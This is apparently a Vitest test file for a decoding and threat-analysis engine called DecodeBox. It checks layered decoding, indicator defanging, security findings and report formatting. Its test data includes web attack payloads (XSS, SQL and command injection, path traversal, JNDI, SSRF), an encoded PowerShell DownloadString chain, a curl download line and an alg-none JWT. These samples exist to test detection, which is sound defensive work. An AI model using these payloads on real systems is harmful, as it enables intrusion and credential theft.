import { describe, expect, it, vi } from 'vitest';
import { analyse, flatten, hints, inspect, toMarkdown } from '../../src/engine/index';
import { extractIndicators } from '../../src/engine/analysis/indicators';
import * as detection from '../../src/engine/detection/detect';
import * as embedded from '../../src/engine/detection/embedded';
import { getOperation } from '../../src/engine/operations';
import { runtime } from '../../src/engine/runtime';

const LAYERED =
  'SDRzSUFBQUFBQUFBQ2hYTnpXNkNRQUJGNFZjaHN5NXFXazBOaVlzei9FbEZLYkVtYlhjSUU2QWlUQ3AyYkp1K2V6UEw4eTN1L1JYbHVSS2UwSU5SbjVkR2RaM2o5b04yWE9NMGJWV3AzbkZWWHpyN1hFWkVOUWtNaEhQZWMvbUFQK1BGeUpaNHNQM0JPaWRCWnNRSEtyZ1NsZFpid2kxSHBMWityT1VNLzBSYXk1QjRTV1hrbGRod05MSWh6amtZT1dPZFVPVFdTemJRRTlkVVdJZXM1Z3QveVRablFaQ1ExdHdJM3Nqc1h4RGFYaENjU08yZVA2ZEUvbGgvTW1oWXJjU2RLTytGSjVweDFONTBlaTY2dG15SDY4VlZ0K0tzT3pVWkJ6MnRpMUZOZEtQRm5UaXBiK0VKTmdsSnRvK3lZTGQ3REYvWlBxZWgrUHNIQ3o5RSt6c0JBQUE9';

describe('analysis', () => {
  it('unwraps every layer and reaches the payload', async () => {
    const result = await analyse(LAYERED);
    const nodes = flatten(result.root);
    const formats = nodes.map((node) => node.format);

    expect(formats).toContain('Base64');
    expect(formats).toContain('gzip');
    expect(result.maxDepth).toBeGreaterThanOrEqual(3);

    expect(nodes.some((node) => node.output.includes('malicious-example'))).toBe(true);

    const deepest = nodes.sort((a, b) => b.depth - a.depth)[0];
    expect(deepest?.output).toContain('DownloadString');
    expect(deepest?.depth).toBeGreaterThanOrEqual(6);

    expect(
      nodes.some((node) => node.origin !== undefined),
      'no branch came from an embedded region',
    ).toBe(true);
  });

  it('finds indicators that only exist several layers down', async () => {
    const result = await analyse(LAYERED);
    const values = result.indicators.map((i) => i.value);

    expect(values.some((v) => v.includes('malicious-example.top'))).toBe(true);
    expect(result.indicators.some((i) => i.kind === 'url')).toBe(true);

    for (const indicator of result.indicators) {
      expect(indicator.path.length).toBeGreaterThan(0);
      expect(indicator.depth).toBeGreaterThanOrEqual(0);
    }
  });

  it('defangs indicators so a report is safe to paste', async () => {
    const result = await analyse(LAYERED);
    const url = result.indicators.find((i) => i.kind === 'url');

    expect(url?.defanged).not.toContain('http://');
    expect(url?.defanged).toContain('hxxp');
    expect(url?.defanged).not.toContain('.top');
    expect(url?.defanged).toContain('[.]');
  });

  it('defangs an IPv6 address, which has no dots to neutralise', () => {
    const [found] = extractIndicators('callback to 2001:0db8:85a3:0000:0000:8a2e:0370:7334 now', 0, 'Input');

    expect(found?.kind).toBe('ipv6');
    expect(found?.defanged).not.toBe(found?.value);
    expect(found?.defanged).toContain('[:]');
    expect(found?.defanged).not.toMatch(/[0-9a-f]:[0-9a-f]/i);
  });

  /*
   * Three colon-separated hex groups is also the shape of a clock, so every
   * log timestamp used to be reported as an IPv6 address.
   */
  it('tells an IPv6 address apart from a timestamp, a MAC address and a ratio', () => {
    const ipv6 = (text: string) =>
      extractIndicators(text, 0, 'Input')
        .filter((i) => i.kind === 'ipv6')
        .map((i) => i.value);

    expect(ipv6('at 2026-09-20 11:02:14 WARN auth')).toEqual([]);
    expect(ipv6('mac 00:1b:44:11:3a:b7 seen')).toEqual([]);
    expect(ipv6('a ratio of 3:2:1 today')).toEqual([]);

    expect(ipv6('host fe80::1 is up')).toEqual(['fe80::1']);
    expect(ipv6('beacon to 2001:db8::ff00:42:8329 seen')).toEqual(['2001:db8::ff00:42:8329']);
    expect(ipv6('full 2001:0db8:85a3:0000:0000:8a2e:0370:7334 here')).toEqual([
      '2001:0db8:85a3:0000:0000:8a2e:0370:7334',
    ]);
  });

  it('defangs the URL a command was built around', () => {
    const found = extractIndicators('curl http://drop.example.com/a.bin -o x', 0, 'Input').find(
      (i) => i.kind === 'command',
    );

    expect(found?.defanged).toContain('hxxp');
    expect(found?.defanged).not.toContain('http://');
    expect(found?.defanged).not.toContain('drop.example.com');
  });

  it('finds a Nano (XNO) wallet address and ignores a malformed one', () => {
    const nano = 'nano_3t6k35gi95xu6tergt6p69ck76ogmitsa8mnijtpxm9fkcm736xtoncuohr3';
    const xrb = nano.replace('nano_', 'xrb_');
    const wallets = (text: string) =>
      extractIndicators(text, 0, 'Input')
        .filter((i) => i.kind === 'wallet')
        .map((i) => i.value);

    expect(wallets(`send 50 XNO to ${nano} to unlock`)).toEqual([nano]);
    expect(wallets(`legacy ${xrb}`)).toEqual([xrb]);
    // too short, and 'l' is outside Nano's base32 alphabet
    expect(wallets(nano.slice(0, -1))).toEqual([]);
    expect(wallets(`${nano.slice(0, -1)}l`)).toEqual([]);
    // too long
    expect(wallets(`${nano}a`)).toEqual([]);
    // the first character after the prefix must be 1 or 3
    expect(wallets(`nano_2${nano.slice(6)}`)).toEqual([]);
    // 0, 2 and v are outside the alphabet too
    for (const c of ['0', '2', 'v']) {
      expect(wallets(`${nano.slice(0, 20)}${c}${nano.slice(21)}`)).toEqual([]);
    }
  });

  it('leaves alone the kinds nothing would linkify', () => {
    const path = extractIndicators('dropped to C:\\Users\\Public\\svc.exe today', 0, 'Input').find(
      (i) => i.kind === 'path',
    );

    expect(path?.defanged).toBe(path?.value);
  });

  it('raises the security findings the content justifies', async () => {
    const result = await analyse(LAYERED);
    const ids = result.findings.map((f) => f.id);

    expect(ids, 'the cloud credential was missed').toContain('cloud-credential');
    expect(ids, 'the encoded PowerShell was missed').toContain('powershell-encoded');
    expect(ids, 'the nesting depth was not flagged').toContain('deep-nesting');

    expect(result.findings[0]?.severity).toBe('critical');
  });

  it('gives every finding something a person can act on', async () => {
    const result = await analyse(LAYERED);
    for (const finding of result.findings) {
      expect(finding.title.length, `${finding.id} has no title`).toBeGreaterThan(5);
      expect(finding.detail.length, `${finding.id} has a thin explanation`).toBeGreaterThan(40);
      expect(finding.evidence.length, `${finding.id} cites no evidence`).toBeGreaterThan(0);
      expect(finding.path.length).toBeGreaterThan(0);
    }
  });

  it('finds a payload embedded in one field of a larger structure', async () => {
    const secret = 'the exfil host is 203.0.113.44 and the operator is root@example.org';
    const body = JSON.stringify({
      id: 1042,
      status: 'ok',
      note: 'nothing to see',
      blob: Buffer.from(secret).toString('base64'),
    });

    const result = await analyse(body);
    const outputs = flatten(result.root).map((n) => n.output);

    expect(outputs.some((o) => o.includes('exfil host'))).toBe(true);
    expect(result.indicators.some((i) => i.value === '203.0.113.44')).toBe(true);
    expect(result.indicators.some((i) => i.kind === 'email')).toBe(true);

    expect(flatten(result.root).some((n) => n.origin !== undefined)).toBe(true);
  });

  it('detects the classic web attack payloads once decoded', async () => {
    const cases: Array<[string, string]> = [
      ['%3Cscript%3Ealert(1)%3C%2Fscript%3E', 'xss-payload'],
      ["%27%20OR%20%271%27%3D%271%20--%20", 'sql-injection'],
      ['%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd', 'path-traversal'],
      ['JHtqbmRpOmxkYXA6Ly9hdHRhY2tlci5jb20vYX0=', 'jndi-injection'],
      ['aHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhLw==', 'ssrf-metadata'],
    ];

    for (const [input, expected] of cases) {
      const result = await analyse(input);
      expect(
        result.findings.map((f) => f.id),
        `missed ${expected} in ${input.slice(0, 32)}`,
      ).toContain(expected);
    }
  });

  it('does not flag benign PEM/PGP blocks, dividers or prose as sql-injection', async () => {
    const benign = [
      '-----BEGIN CERTIFICATE-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A\n-----END CERTIFICATE-----',
      '-----BEGIN PGP PUBLIC KEY BLOCK-----\nmQENBFexampleKeyMaterial==\n-----END PGP PUBLIC KEY BLOCK-----',
      "Don't forget to review the notes.\n\n---",
      'Best regards,\nAlice\n-- ',
      'Please select an option --',
      "He said 'hello' -- and left",
      'color: red; --primary: blue;',
    ];

    for (const input of benign) {
      const analysed = await analyse(input);
      const inspected = await inspect(input);

      expect(analysed.findings.map((f) => f.id), `analyse() false positive on ${input}`).not.toContain(
        'sql-injection',
      );
      expect(
        inspected.analysis.findings.map((f) => f.id),
        `inspect() false positive on ${input}`,
      ).not.toContain('sql-injection');
    }
  });

  it('still detects genuine sql-injection comment payloads through analyse() and inspect()', async () => {
    const payloads = [
      "admin'--",
      "admin' --",
      "admin')--",
      "admin'-- -",
      "user=admin'--&pass=123",
      "' OR 'a'='a' --",
      '1; DROP TABLE users --',
      '1 OR 1=1 --',
      Buffer.from('1; DROP TABLE users --').toString('base64'),
    ];

    for (const input of payloads) {
      const analysed = await analyse(input);
      const inspected = await inspect(input);

      expect(analysed.findings.map((f) => f.id), `analyse() missed ${input}`).toContain(
        'sql-injection',
      );
      expect(inspected.analysis.findings.map((f) => f.id), `inspect() missed ${input}`).toContain(
        'sql-injection',
      );
    }
  });

  it('does not flag benign query parameters, cookies or key-value headers as command-injection', async () => {
    const benign = [
      'https://example.com/items?type=book&id=42',
      'https://example.com/search?q=test&cat=news',
      'Cookie: theme=dark; id=123',
      'Cookie: theme=dark; id = 123',
      'https://example.com/items?a=1&id-token=abc&id[]=42&cat.name=books',
      'status=ok; id: 42',
      'type=book&sh=1&nc=0&ls=true',
    ];

    for (const input of benign) {
      const analysed = await analyse(input);
      const inspected = await inspect(input);

      expect(
        analysed.findings.map((f) => f.id),
        `analyse() false positive on ${input}`,
      ).not.toContain('command-injection');
      expect(
        inspected.analysis.findings.map((f) => f.id),
        `inspect() false positive on ${input}`,
      ).not.toContain('command-injection');
    }
  });

  it('still detects genuine command-injection chains through analyse() and inspect()', async () => {
    const payloads = [
      '1; id',
      'foo; id\n=bar',
      'https://example.com/ping?host=127.0.0.1;id&debug=1',
      'foo && cat /etc/passwd',
      'foo; cat</etc/passwd',
      'x | whoami',
      '`uname -a`',
      "a; sh -c 'id'",
      '$(id)',
      Buffer.from('foo && cat /etc/passwd').toString('base64'),
    ];

    for (const input of payloads) {
      const analysed = await analyse(input);
      const inspected = await inspect(input);

      expect(analysed.findings.map((f) => f.id), `analyse() missed ${input}`).toContain(
        'command-injection',
      );
      expect(inspected.analysis.findings.map((f) => f.id), `inspect() missed ${input}`).toContain(
        'command-injection',
      );
    }
  });

  it('flags a decoded Mach-O executable in either byte order', async () => {
    for (const magic of [
      [0xfe, 0xed, 0xfa, 0xce],
      [0xfe, 0xed, 0xfa, 0xcf],
      [0xce, 0xfa, 0xed, 0xfe],
      [0xcf, 0xfa, 0xed, 0xfe],
    ]) {
      const input = Buffer.from([...magic, 0, 0, 0, 0]).toString('base64');
      const result = await analyse(input);
      expect(
        result.findings.find((f) => f.id === 'embedded-executable')?.evidence,
        Buffer.from(magic).toString('hex'),
      ).toBe('Mach-O');
    }
  });

  it('flags a JWT that asks not to be verified', async () => {
    const token =
      'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwiYWRtaW4iOnRydWV9.';
    const result = await analyse(token);
    expect(result.findings.map((f) => f.id)).toContain('jwt-alg-none');
    expect(result.findings.find((f) => f.id === 'jwt-alg-none')?.severity).toBe('critical');
  });

  it('stays quiet on ordinary content', async () => {
    const result = await analyse(
      'The deployment failed twice last night and nobody was paged about it.',
    );
    expect(result.findings.filter((f) => f.severity !== 'info')).toEqual([]);
    expect(result.maxDepth).toBe(0);
  });

  it('reports truncated analysis when indicator or finding scans hit their limits', async () => {
    const result = await analyse('x'.repeat(256 * 1024) + '\nAKIA1234567890123456');

    expect(result.truncated).toBe(true);
    expect(toMarkdown(result)).toContain(
      '> **Warning:** Analysis reached a limit; findings and indicators may be incomplete.',
    );
  });

  it('reports truncation when embedded scanning reaches its input limit', async () => {
    const result = await analyse('x'.repeat(65533) + '!testbTRzaA==', { maxDepth: 1 });

    expect(result.truncated).toBe(true);
    expect(result.root.children).toEqual([]);
  });

  it('reports embedded-scan truncation only beyond 64 KiB and warns in the report', async () => {
    const atLimit = await analyse('x'.repeat(64 * 1024), { maxDepth: 1 });
    expect(atLimit.truncated).toBe(false);

    const beyondLimit = await analyse('x'.repeat(64 * 1024 + 1), { maxDepth: 1 });
    expect(beyondLimit.truncated).toBe(true);
    expect(toMarkdown(beyondLimit)).toContain(
      '> **Warning:** Analysis reached a limit; findings and indicators may be incomplete.',
    );
  });

  it('finds embedded payloads within the scan limit without reporting truncation', async () => {
    const embeddedSpy = vi.spyOn(embedded, 'findEmbeddedWithStatus');

    try {
      const result = await analyse('prefix!testbTRzaA==', { maxDepth: 1 });

      expect(result.truncated).toBe(false);
      expect(result.root.children[0]?.output).toBe('m4sh');
      expect(embeddedSpy).toHaveBeenCalledTimes(1);
    } finally {
      embeddedSpy.mockRestore();
    }
  });

  it('reports finding-scan truncation while still scanning indicators', async () => {
    const secret = 'AKIA1234567890123456';
    const result = await analyse('x'.repeat(128 * 1024) + `\n${secret}`);

    expect(result.truncated).toBe(true);
    expect(toMarkdown(result)).toContain(
      '> **Warning:** Analysis reached a limit; findings and indicators may be incomplete.',
    );
    expect(result.indicators.some((indicator) => indicator.value === secret)).toBe(true);
    expect(result.findings.some((finding) => finding.id === 'cloud-credential')).toBe(false);
  });

  it('detects credentials normally when the scan input is below its limits', async () => {
    const secret = 'AKIA1234567890123456';
    const result = await analyse(secret);

    expect(result.truncated).toBe(false);
    expect(result.indicators.some((indicator) => indicator.value === secret)).toBe(true);
    expect(result.findings.some((finding) => finding.id === 'cloud-credential')).toBe(true);
  });

  it('does not look beyond the configured analysis depth', async () => {
    let payload = 'the innermost secret';
    for (let i = 0; i < 3; i++) {
      payload = Buffer.from(payload).toString('base64');
    }

    const result = await analyse(payload, { maxDepth: 1 });

    expect(result.maxDepth).toBe(1);
    expect(result.truncated).toBe(false);
  });

  it('does not decode or scan embedded content at depth zero', async () => {
    const detectSpy = vi.spyOn(detection, 'detect');
    const embeddedSpy = vi.spyOn(embedded, 'findEmbeddedWithStatus');

    try {
      const result = await analyse('A'.repeat(64_000), { maxDepth: 0 });

      expect(result.maxDepth).toBe(0);
      expect(result.truncated).toBe(false);
      expect(detectSpy).not.toHaveBeenCalled();
      expect(embeddedSpy).not.toHaveBeenCalled();
    } finally {
      detectSpy.mockRestore();
      embeddedSpy.mockRestore();
    }
  });

  it('does not report truncation when a completed chain reaches both limits', async () => {
    const payload = Buffer.from('plain text').toString('base64');
    const result = await analyse(payload, { maxDepth: 1, maxNodes: 2 });

    expect(result.maxDepth).toBe(1);
    expect(result.nodes).toBe(2);
    expect(result.truncated).toBe(false);
  });

  it('reports truncation when the node budget skips embedded scanning', async () => {
    const inner = Buffer.from('secret payload here').toString('base64');
    const payload = Buffer.from(`prefix ${inner}`).toString('base64');

    const result = await analyse(payload, {
      maxDepth: 5,
      maxNodes: 2,
    });

    expect(result.nodes).toBe(2);
    expect(result.truncated).toBe(true);
  });

  it('finds embedded payloads when the node budget allows embedded scanning', async () => {
    const inner = Buffer.from('secret payload here').toString('base64');
    const payload = Buffer.from(`prefix ${inner}`).toString('base64');

    const result = await analyse(payload, {
      maxDepth: 5,
      maxNodes: 3,
    });

    expect(flatten(result.root).some((node) => node.output.includes('secret payload here'))).toBe(true);
  });

  it('does not report truncation when the chain ends at the depth limit', async () => {
    const payload = Buffer.from('plain text').toString('base64');

    const result = await analyse(payload, { maxDepth: 1 });

    expect(result.maxDepth).toBe(1);
    expect(result.truncated).toBe(false);
  });

  it('does not decode or scan when the node budget is already exhausted', async () => {
    const detectSpy = vi.spyOn(detection, 'detect');
    const embeddedSpy = vi.spyOn(embedded, 'findEmbeddedWithStatus');

    try {
      const result = await analyse('A'.repeat(64_000), { maxNodes: 1 });

      expect(result.nodes).toBe(1);
      expect(result.truncated).toBe(false);
      expect(detectSpy).not.toHaveBeenCalled();
      expect(embeddedSpy).not.toHaveBeenCalled();
    } finally {
      detectSpy.mockRestore();
      embeddedSpy.mockRestore();
    }
  });

  it('does not scan embedded content after whole-payload decoding exhausts the node budget', async () => {
    const embeddedSpy = vi.spyOn(embedded, 'findEmbeddedWithStatus');

    try {
      const payload = Buffer.from('plain text').toString('base64');
      const result = await analyse(payload, { maxNodes: 2 });

      expect(result.nodes).toBe(2);
      expect(embeddedSpy).not.toHaveBeenCalled();
    } finally {
      embeddedSpy.mockRestore();
    }
  });

  it('stays inside its budget on adversarial input', async () => {
    let payload = 'the innermost secret';
    for (let i = 0; i < 20; i++) payload = Buffer.from(payload).toString('base64');

    const started = Date.now();
    const result = await analyse(payload, { maxNodes: 24, budgetMs: 1500 });

    expect(Date.now() - started).toBeLessThan(6000);
    expect(result.nodes).toBeLessThanOrEqual(25);
  });

  it('propagates the analysis deadline into shifted-window decoding', async () => {
    const base64 = getOperation('from-base64');
    if (!base64) throw new Error('Missing From Base64 operation');

    // Isolate embedded detection. Expire the clock only after the full run
    // and the first shifted window have actually been decoded.
    const detectSpy = vi.spyOn(detection, 'detect').mockResolvedValue([]);
    const decode = vi.spyOn(base64, 'run');
    const clock = vi.spyOn(runtime, 'now').mockImplementation(() =>
      decode.mock.calls.length >= 2 ? 11 : 0,
    );
    try {
      const result = await analyse('testbTRzaA==', { budgetMs: 10, maxDepth: 1 });

      expect(decode.mock.calls.map(([text]) => text)).toEqual(['testbTRzaA==', 'estbTRza']);
      expect(result.truncated).toBe(true);
    } finally {
      clock.mockRestore();
      decode.mockRestore();
      detectSpy.mockRestore();
    }
  });

  // #99: the embedded scan runs inside one synchronous call, so the deadline
  // check in the loop body never ran while it worked, and an empty result never
  // reached the check at all. The analysis then ran past its budget and still
  // reported truncated: false.
  it('reports truncation when the embedded scan alone overruns the budget', async () => {
    const input = ('A'.repeat(32) + '!').repeat(1986).slice(0, 65536);

    const result = await analyse(input, { budgetMs: 1, maxDepth: 1, maxNodes: 128 });

    expect(result.truncated).toBe(true);
  });

  it('produces a report that is safe to paste into a ticket', async () => {
    const markdown = toMarkdown(await analyse(LAYERED));

    expect(markdown).toContain('# DecodeBox analysis');
    expect(markdown).toContain('## Findings');
    expect(markdown).toContain('## Indicators');
    expect(markdown).not.toContain('http://malicious-example.top');
    expect(markdown).toContain('hxxp');
  });

  it('keeps indicator values with Markdown syntax inside a safe table code span', async () => {
    const analysis = await analyse('plain text');
    const value = 'powershell `whoami` | Write-Output\nnext';
    const markdown = toMarkdown({
      ...analysis,
      indicators: [{ kind: 'command', value, defanged: value, depth: 0, path: 'Input' }],
    });
    const row = markdown.split('\n').find((line) => line.startsWith('| command |'));

    expect(row).toBe('| command | ``powershell `whoami` ``&#124;` Write-Output next` | Input |');
  });

  it('escapes a pipe at the truncation boundary without leaving a dangling escape', async () => {
    const analysis = await analyse('plain text');
    const value = 'a'.repeat(119) + '|tail';
    const markdown = toMarkdown({
      ...analysis,
      indicators: [{ kind: 'command', value, defanged: value, depth: 0, path: 'Input' }],
    });
    const row = markdown.split('\n').find((line) => line.startsWith('| command |'));

    expect(row).toBe(`| command | \`${'a'.repeat(119)}\`&#124; | Input |`);
  });

  it('preserves backslash counts before pipes without splitting the GFM table cell', async () => {
    const analysis = await analyse('plain text');
    const cases: Array<[string, string]> = [
      ['powershell a|b', '`powershell a`&#124;`b`'],
      ['powershell a\\|b', '`powershell a\\`&#124;`b`'],
      ['a\\\\|b', '`a\\\\`&#124;`b`'],
    ];

    const rows = cases.map(([value]) => {
      const markdown = toMarkdown({
        ...analysis,
        indicators: [{ kind: 'command', value, defanged: value, depth: 0, path: 'Input' }],
      });
      return markdown.split('\n').find((line) => line.startsWith('| command |'));
    });

    expect(rows).toEqual(cases.map(([, cell]) => `| command | ${cell} | Input |`));
    expect(new Set(rows).size).toBe(cases.length);
  });

  it('preserves Windows path and registry backslashes in indicator code spans', async () => {
    const analysis = await analyse('plain text');
    const path = 'C:\\Temp\\demo.txt';
    const registry = 'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
    const markdown = toMarkdown({
      ...analysis,
      indicators: [
        { kind: 'path', value: path, defanged: path, depth: 0, path: 'Input' },
        { kind: 'registry', value: registry, defanged: registry, depth: 0, path: 'Input' },
      ],
    });

    expect(markdown).toContain(`| path | \`${path}\` | Input |`);
    expect(markdown).toContain(`| registry | \`${registry}\` | Input |`);
  });

  it('includes recovered flags and paths when present while preserving no-flag and defanging behavior', async () => {
    const layered = await analyse(LAYERED);
    const baseline = toMarkdown(layered);
    expect(toMarkdown(layered, [])).toBe(baseline);
    expect(baseline).not.toContain('## Flags');

    const withFlagAndIndicators = toMarkdown(layered, [
      { text: 'flag{with_indicators}', depth: 1, path: 'Base64', known: true },
    ]);
    expect(withFlagAndIndicators).toContain('## Flags');
    expect(withFlagAndIndicators).toContain('flag{with_indicators}');
    expect(withFlagAndIndicators).not.toContain('http://malicious-example.top');
    expect(withFlagAndIndicators).toContain('hxxp');

    const doubleB64 = 'Wm14aFozdGtiM1ZpYkdWZlltRnpaVFkwZlE9PQ==';
    const [b64Analysis, b64Ctf] = await Promise.all([analyse(doubleB64), hints(doubleB64)]);
    const b64Md = toMarkdown(b64Analysis, b64Ctf.flags);
    expect(b64Md).toContain('## Flags');
    expect(b64Md).toContain(`- \`flag{double_base64}\` — ${b64Ctf.flags[0]!.path}`);

    const directInput = 'flag{in_original_input}';
    const [directAnalysis, directCtf] = await Promise.all([analyse(directInput), hints(directInput)]);
    const directMd = toMarkdown(directAnalysis, directCtf.flags);
    expect(directMd).toContain('- `flag{in_original_input}` — in the input');

    const multiMd = toMarkdown(b64Analysis, [
      { text: 'flag{first}', depth: 0, path: 'Input', known: true },
      { text: 'flag{a\\|b`c*d\ne}', depth: 1, path: 'Base64 | Hex', known: true },
      { text: '`edge`', depth: 1, path: 'Base64', known: true },
      { text: 'flag{https://evil.example/payload}', depth: 1, path: 'Base64', known: true },
    ]);
    expect(multiMd).toContain('- `flag{first}` — in the input');
    expect(multiMd).toContain('- ``flag{a\\|b`c*d e}`` — Base64 | Hex');
    expect(multiMd).toContain('- `` `edge` `` — Base64');
    expect(multiMd).toContain('- `flag{hxxps[://]evil[.]example/payload}` *(defanged)* — Base64');
    expect(multiMd).not.toContain('https://evil.example');
  });

  it('handles empty and hostile input without throwing', async () => {
    for (const input of ['', '   ', '\0\0\0', 'a'.repeat(20000), '💣']) {
      const result = await analyse(input, { budgetMs: 800 });
      expect(result.root).toBeDefined();
      expect(Array.isArray(result.findings)).toBe(true);
      expect(Array.isArray(result.indicators)).toBe(true);
    }
  }, 30000);
});
